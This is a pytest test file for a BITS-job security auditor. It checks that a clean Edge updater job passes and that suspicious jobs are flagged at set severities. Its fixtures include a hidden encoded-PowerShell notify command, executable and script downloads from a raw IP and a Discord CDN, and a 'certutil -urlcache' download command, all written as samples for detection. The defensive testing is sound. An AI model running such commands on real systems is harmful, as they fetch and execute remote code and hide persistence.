from __future__ import annotations

import json
import os

import pytest

from dreamav.scan import bits_guard


def _clean_edge_job():
    return {
        "scope": "current_user",
        "job_id": "11111111-2222-3333-4444-555555555555",
        "display_name": "Edge Component Updater",
        "description": "d07115b9-615f-46e9-9a41-916326c9561d",
        "owner": "PC\\user",
        "job_state": "Transferred",
        "transfer_type": "Download",
        "priority": "Normal",
        "bytes_total": 103918,
        "bytes_transferred": 103918,
        "notify_cmd_line": ["", ""],
        "notify_flags": "JobTransferred, JobError",
        "file_list": [r"C:\Users\user\AppData\Local\Temp\edge\update.BitsFile"],
    }


def test_clean_system_update_job_is_not_flagged():
    result = bits_guard.audit_bits_jobs([_clean_edge_job()])
    assert result["ok"] is True
    assert result["total"] == 1
    assert result["risky_count"] == 0
    assert result["clean_count"] == 1
    assert result["items"] == []
    all_items = bits_guard.audit_bits_jobs([_clean_edge_job()], include_clean=True)
    assert len(all_items["items"]) == 1
    assert all_items["items"][0]["severity"] == "none"
    assert all_items["items"][0]["kind_label"] == "BITS 后台传输任务"


def test_notify_cmdline_powershell_is_critical():
    job = _clean_edge_job()
    job.update({
        "display_name": "Updater",
        "job_id": "abc",
        "notify_cmd_line": [
            "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA",
        ],
    })
    result = bits_guard.audit_bits_jobs([job])
    assert result["ok"] is True
    assert result["risky_count"] == 1
    item = result["items"][0]
    assert item["severity"] == "critical"
    assert item["risky"] is True
    assert "notify_cmd_suspicious" in item["issues"]
    assert item["target"].lower().startswith("powershell")
    assert "NotifyCmdLine" in item["risk_reason"]


def test_benign_notify_command_is_high_not_clean():
    job = {
        "job_id": "n1",
        "display_name": "Company updater",
        "notify_cmd_line": [r"C:\Program Files\Vendor\notify.exe /done"],
        "file_list": [r"C:\Program Files\Vendor\payload.cab"],
    }
    result = bits_guard.audit_bits_jobs([job])
    assert result["risky_count"] == 1
    assert result["items"][0]["severity"] == "high"
    assert "notify_cmd_present" in result["items"][0]["issues"]


def test_executable_payload_from_raw_ip_is_high():
    job = {
        "job_id": "dl1",
        "display_name": "Driver package",
        "file_list": ["http://203.0.113.9/update/driver.exe"],
    }
    result = bits_guard.audit_bits_jobs([job])
    assert result["risky_count"] == 1
    item = result["items"][0]
    assert item["severity"] == "high"
    assert "executable_payload" in item["issues"]
    assert "suspicious_download_source" in item["issues"]


def test_suspicious_host_script_payload_is_high():
    job = {
        "job_id": "dl2",
        "display_name": "sync",
        "file_list": ["https://cdn.discordapp.com/attachments/1/2/run.ps1"],
    }
    result = bits_guard.audit_bits_jobs([job])
    assert result["risky_count"] == 1
    assert result["items"][0]["severity"] == "high"
    assert "suspicious_download_source" in result["items"][0]["issues"]


def test_description_command_tokens_are_medium():
    job = {
        "job_id": "d1",
        "display_name": "update",
        "description": "cmd /c certutil -urlcache -f https://x.test/a",
        "file_list": [r"C:\Windows\Temp\a.BitsFile"],
    }
    result = bits_guard.audit_bits_jobs([job])
    assert result["risky_count"] == 1
    assert result["items"][0]["severity"] in ("medium", "high")
    assert "suspicious_description" in result["items"][0]["issues"]


def test_parse_enumerator_output_accepts_single_job_object_and_notes():
    payload = {
        "ok": True,
        "jobs": _clean_edge_job(),  # PowerShell may flatten a single-element array
        "notes": ["all_users: 拒绝访问"],
    }
    records = bits_guard.parse_bits_enumerator_output(json.dumps(payload))
    assert len(records) == 1
    assert records[0]["display_name"] == "Edge Component Updater"
    assert records[0]["notify_cmd_line"] == []


def test_audit_live_windows_is_read_only_and_ok():
    if os.name != "nt":
        pytest.skip("BITS 枚举仅在 Windows 可用")
    result = bits_guard.audit_bits_jobs(limit=50, include_clean=False)
    assert result["ok"] is True, result.get("error")
    assert isinstance(result["total"], int)
    assert isinstance(result["items"], list)
    assert result["risky_count"] == len(
        [row for row in result["items"] if row.get("risky")]
    ) or result["risky_count"] >= len([row for row in result["items"] if row.get("risky")])
